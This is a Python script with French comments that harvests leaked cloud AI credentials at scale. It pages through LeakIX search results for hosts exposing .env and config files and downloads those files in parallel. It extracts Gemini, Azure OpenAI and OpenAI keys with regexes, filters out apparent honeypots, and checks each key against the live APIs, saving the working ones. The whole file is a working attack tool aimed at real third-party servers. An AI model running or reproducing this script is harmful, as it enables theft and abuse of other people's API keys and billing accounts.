#!/usr/bin/env python3
"""HARVEST AUTONOME - respecte la limite LeakIX (1 req / 26s).

Contrainte mesuree : x-limited-for ~25.7s par cle API.
-> un seul flux sequentiel, 27s entre requetes.
-> budget 5h20 = ~700 requetes = ~14 000 evenements = plusieurs milliers d'hotes.
-> le telechargement des .env et les tests se font EN PARALLELE (pas limites par LeakIX).

Sortie : results/hits_auto.json + keys log.
"""
import json, os, re, ssl, subprocess, threading, time
import urllib.error, urllib.parse, urllib.request
from concurrent.futures import ThreadPoolExecutor
from collections import Counter

LXKEY = os.environ.get("LXKEY", "")
OUT = "results"
os.makedirs(OUT, exist_ok=True)
BUDGET = int(os.environ.get("BUDGET", "19000"))
DELAY = float(os.environ.get("DELAY", "27"))
T0 = time.time()

UA = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0"}
CTX = ssl.create_default_context(); CTX.check_hostname = False; CTX.verify_mode = ssl.CERT_NONE

RE_AIZA = re.compile(r"AIza[0-9A-Za-z_\-]{35}")
RE_AQ = re.compile(r"AQ\.Ab[0-9A-Za-z_\-]{30,70}")
RE_SK = re.compile(r"sk-(?:proj-|ant-api03-)?[A-Za-z0-9_\-]{24,}")
RE_EP = re.compile(r"https://([a-z0-9][a-z0-9\-]{2,40})\.(?:openai|services\.ai|cognitiveservices)\.azure\.com", re.I)
RE_KEY32 = re.compile(r"\b([0-9a-f]{32})\b")
RE_DEP = re.compile(r"(?:deployment|deployment_name)[\"']?\s*[:=]\s*[\"']([A-Za-z0-9\.\-_]{2,60})", re.I)
RE_VER = re.compile(r"api[-_]version[\"']?\s*[:=]\s*[\"']([0-9a-z\-]{6,30})", re.I)
RE_LINE = re.compile(r"^[ \t]*([A-Za-z][A-Za-z0-9_]{2,40})[ \t]*=[ \t]*(.{1,300})$", re.M)
HONEY = re.compile(r"madeulook|fuckyou|internal\.invalid|changeme|your[_-]?(api|key|endpoint|resource)|"
                   r"placeholder|xxxx|dummy|example\.com|0{24,}|sk-(xxx|test|fake|dummy)|abc123|"
                   r"<your|REDACTED|\*\*\*\*", re.I)

GEM = ["gemini-4-argon", "gemini-4-neon", "gemini-4-carbon"]
AZ_MODELS = ["gpt-6.2-astra", "gpt-6.2-sol", "gpt-6.1-sol", "gpt-6-luna",
             "gpt-5.6-luna", "gpt-6.2", "gpt-6", "model-router",
             "gpt-5.1", "gpt-5", "gpt-4.1", "gpt-4o"]
AZ_VERS = ["2025-04-01-preview", "2025-01-01-preview", "2024-12-01-preview", "2024-10-21"]
OA_MODELS = ["gpt-6.2-astra", "gpt-6.2-sol", "gpt-6.1-sol", "gpt-6-luna", "gpt-5.6-luna",
             "gpt-6.2", "gpt-6", "gpt-5.1", "gpt-5", "gpt-4.1", "gpt-4o", "o3", "o4-mini"]

# requetes : plugins + variables cibles, ordonnees par rendement observe
QUERIES = [
    "plugin:DotEnvConfigPlugin",
    "plugin:ConfigJsonHttp",
    "plugin:DotEnvConfigPlugin GEMINI",
    "plugin:DotEnvConfigPlugin GOOGLE",
    "plugin:DotEnvConfigPlugin AZURE",
    "plugin:DotEnvConfigPlugin OPENAI",
    "plugin:DotEnvConfigPlugin API_KEY",
    "plugin:DotEnvConfigPlugin AIza",
    "gemini",
    "AIza",
    "GEMINI_API_KEY",
    "AZURE_OPENAI",
    "openai.azure.com",
    "OPENAI_API_KEY",
    "plugin:EnvPlugin",
    "plugin:ConfigJsonHttp gemini",
    "plugin:DotEnvConfigPlugin SECRET",
    "plugin:DotEnvConfigPlugin DATABASE",
    "plugin:DotEnvConfigPlugin prod",
    "plugin:DotEnvConfigPlugin node",
]
MAXPAGE = 400

lock = threading.Lock()
stats = Counter()
hosts = {}
hits = []
tested = set()
ratelimit_hits = [0]

# ---------------- LeakIX (sequentiel, respecte la limite) ----------------
def lx(q, page):
    u = ("https://leakix.net/search?scope=leak&q=" + urllib.parse.quote(q) +
         "&page=" + str(page))
    cmd = ["curl", "-s", "-m", "30", "-w", "\n@@%{http_code}", "-H", "api-key: " + LXKEY,
           "-H", "Accept: application/json", u]
    try:
        r = subprocess.run(cmd, capture_output=True, timeout=38)
        out = r.stdout.decode("utf-8", "replace")
        parts = out.rsplit("\n@@", 1)
        body = parts[0] if len(parts) > 1 else out
        code = parts[1].strip() if len(parts) > 1 else "?"
        d = json.loads(body) if body.strip().startswith("[") else None
        return code, (d if isinstance(d, list) else [])
    except Exception:
        return "ERR", []


# ---------------- extraction + tests ----------------
def get(u, t=6):
    try:
        r = urllib.request.urlopen(urllib.request.Request(u, headers=UA), timeout=t, context=CTX)
        return r.status, r.read(400_000).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, ""
    except Exception:
        return "ERR", ""


def is_env(txt):
    if not (25 < len(txt) < 400_000): return 0
    h = txt[:300].lower()
    if "<html" in h or "<!doctype" in h or "<head>" in h: return 0
    if h.lstrip().startswith(("{", "[", "<?")): return 0
    return len(RE_LINE.findall(txt))


def t_gem(k, host):
    out = {}
    for m in GEM:
        body = json.dumps({"contents": [{"parts": [{"text": "17*23?"}]}],
                           "generationConfig": {"maxOutputTokens": 8}}).encode()
        try:
            r = urllib.request.urlopen(urllib.request.Request(
                "https://generativelanguage.googleapis.com/v1beta/models/" + m +
                ":generateContent?key=" + k, data=body,
                headers={"Content-Type": "application/json"}), timeout=12)
            d = json.loads(r.read().decode())
            p = d["candidates"][0].get("content", {}).get("parts", [])
            out[m] = ["200", (p[0].get("text", "")[:30] if p else "")]
        except urllib.error.HTTPError as e:
            raw = ""
            try: raw = e.read().decode()[:250]
            except Exception: pass
            out[m] = [("429q0" if "limit: 0" in raw else "429rpm") if e.code == 429 else str(e.code), ""]
        except Exception:
            out[m] = ["ERR", ""]
        time.sleep(0.02)
    for m, v in out.items():
        if v[0] == "200":
            with lock:
                hits.append({"type": "GEMINI_200", "key": k, "model": m, "reply": v[1], "host": host})
                stats["GEMINI_200"] += 1
            print("\n  *** GEMINI 200 %s -> %s '%s' [%s]" % (k[:24], m, v[1], host), flush=True)
            return
    if any(v[0] in ("402", "429rpm") for v in out.values()):
        with lock:
            hits.append({"type": "gemini_candidat", "key": k, "res": out, "host": host})
            stats["gem_candidat"] += 1


def t_az(ep, key, deps, vers, host, form="resource"):
    """form: resource -> https://{ep}.openai.azure.com
             portal   -> utilise l'adresse telle quelle
             region   -> https://{region}.api.cognitive.microsoft.com"""
    bases = []
    if form == "portal":
        bases = ["https://%s.services.ai.azure.com" % ep,
                 "https://%s.cognitiveservices.azure.com" % ep,
                 "https://%s.openai.azure.com" % ep]
    elif form == "region":
        bases = ["https://%s.api.cognitive.microsoft.com" % ep]
    else:
        bases = ["https://%s.openai.azure.com" % ep]
    for base in bases:
        for dep in (deps + AZ_MODELS)[:9]:
            dep = (dep or "").strip()
            if not re.match(r"^[A-Za-z0-9\.\-_]{2,60}$", dep):
                continue
            for ver in (vers + AZ_VERS)[:3]:
                u = "%s/openai/deployments/%s/chat/completions?api-version=%s" % (base, dep, ver)
                body = json.dumps({"messages": [{"role": "user", "content": "17*23?"}],
                                   "max_tokens": 10}).encode()
                try:
                    r = urllib.request.urlopen(urllib.request.Request(
                        u, data=body, headers={"api-key": key,
                                               "Content-Type": "application/json"}), timeout=15)
                    d = json.loads(r.read().decode())
                    rep = d["choices"][0]["message"]["content"][:40]
                    with lock:
                        hits.append({"type": "AZURE_200", "endpoint": ep, "key": key,
                                     "deployment": dep, "api_version": ver,
                                     "reply": rep, "host": host, "url_form": form})
                        stats["AZURE_200"] += 1
                    print("\n  *** AZURE 200 %s / %s -> '%s' [%s]" % (base, dep, rep, host), flush=True)
                    return True
                except urllib.error.HTTPError as e:
                    if e.code == 401:
                        break
                    continue
                except Exception:
                    continue
    return False


def t_sk(k, host):
    for m in OA_MODELS:
        body = json.dumps({"model": m, "messages": [{"role": "user", "content": "17*23?"}],
                           "max_tokens": 10}).encode()
        try:
            r = urllib.request.urlopen(urllib.request.Request(
                "https://api.openai.com/v1/chat/completions", data=body,
                headers={"Authorization": "Bearer " + k,
                         "Content-Type": "application/json"}), timeout=15)
            d = json.loads(r.read().decode())
            rep = d["choices"][0]["message"]["content"][:40]
            with lock:
                hits.append({"type": "OPENAI_200", "key": k, "model": m, "reply": rep, "host": host})
                stats["OPENAI_200"] += 1
            print("\n  *** OPENAI 200 %s (%s) '%s' [%s]" % (k[:20], m, rep, host), flush=True)
            return
        except urllib.error.HTTPError as e:
            if e.code in (401, 403):
                return
            continue
        except Exception:
            continue


PATHS = ["/.env", "/.env.local", "/.env.production", "/.env.prod", "/config/.env",
         "/app/.env", "/env", "/.env.backup", "/.env.dev", "/api/.env", "/backend/.env"]


def work_host(h):
    try:
        for p in PATHS:
            st, txt = get("https://" + h + p)
            if st == 200 and is_env(txt) >= 3:
                if HONEY.search(txt[:3000]):
                    with lock: stats["honeypot"] += 1
                    return
                gem = set(RE_AIZA.findall(txt)) | set(RE_AQ.findall(txt))
                eps = [e for e in set(RE_EP.findall(txt)) if not HONEY.search(e)]
                azk = [k for k in set(RE_KEY32.findall(txt)) if not HONEY.search(k)]
                sks = [s for s in set(RE_SK.findall(txt)) if not HONEY.search(s)]
                deps = [d for d in RE_DEP.findall(txt) if d and not HONEY.search(d)]
                vers = [v for v in RE_VER.findall(txt) if v]
                with lock:
                    stats["env_ok"] += 1
                for k in list(gem)[:4]:
                    with lock:
                        if ("g", k) in tested: continue
                        tested.add(("g", k))
                    t_gem(k, h)
                for ep in eps[:2]:
                    for k in azk[:2]:
                        with lock:
                            if ("a", ep + k) in tested: continue
                            tested.add(("a", ep + k))
                        t_az(ep, k, deps, vers, h)
                for s in list(sks)[:4]:
                    with lock:
                        if ("s", s) in tested: continue
                        tested.add(("s", s))
                    t_sk(s, h)
                return
        with lock: stats["sans_env"] += 1
    except Exception:
        with lock: stats["erreur"] += 1


def save(final=False):
    with lock:
        d = {"final": final, "elapsed": int(time.time() - T0), "hosts": len(hosts),
             "stats": dict(stats), "hits": list(hits)}
    json.dump(d, open(os.path.join(OUT, "hits_auto.json"), "w"), indent=1)


# ================= MAIN =================
print("=" * 70, flush=True)
print("HARVEST AUTONOME | 1 req/%ss | budget %ss" % (DELAY, BUDGET), flush=True)
print("=" * 70, flush=True)

pool = ThreadPoolExecutor(max_workers=60)
fired = set()
nreq = 0
t_start = time.time()

for qi, q in enumerate(QUERIES):
    if time.time() - T0 > BUDGET:
        break
    empty = 0
    for page in range(MAXPAGE):
        if time.time() - T0 > BUDGET:
            break
        code, ev = lx(q, page)
        nreq += 1
        if code == "429":
            with lock: ratelimit_hits[0] += 1
            time.sleep(DELAY + 3)
            continue
        if code != "200":
            time.sleep(DELAY)
            continue
        if not ev:
            empty += 1
            if empty >= 2:
                break
            time.sleep(DELAY)
            continue
        empty = 0
        new = 0
        with lock:
            for e in ev:
                h = (e.get("host") or "").split(":")[0].lower().strip()
                if h and "." in h and not h.startswith("*") and h not in hosts:
                    hosts[h] = 1
                    new += 1
        # lance le traitement des nouveaux hotes sans attendre
        with lock:
            fresh = [h for h in hosts if h not in fired][:200]
            for h in fresh:
                fired.add(h)
        for h in fresh:
            pool.submit(work_host, h)

        print("  [%d/%d] %-34s p%-3d +%-3d hotes=%-5d req=%-4d %.0fs" %
              (qi + 1, len(QUERIES), q[:34], page, new, len(hosts), nreq,
               time.time() - t_start), flush=True)
        if nreq % 10 == 0:
            save()
        time.sleep(DELAY)

print("\ncollecte terminee: %d requetes, %d hotes" % (nreq, len(hosts)), flush=True)
print("attente des workers...", flush=True)
pool.shutdown(wait=True)
save(final=True)

print("\n" + "=" * 70, flush=True)
print("RESULTAT", flush=True)
print("=" * 70, flush=True)
print("  hotes=%d env=%d gem200=%d az200=%d oa200=%d" %
      (len(hosts), stats["env_ok"], stats["GEMINI_200"], stats["AZURE_200"],
       stats["OPENAI_200"]), flush=True)
print("  ratelimits=%d requetes=%d" % (ratelimit_hits[0], nreq), flush=True)
for h in hits[:20]:
    print("   ", json.dumps(h)[:170], flush=True)
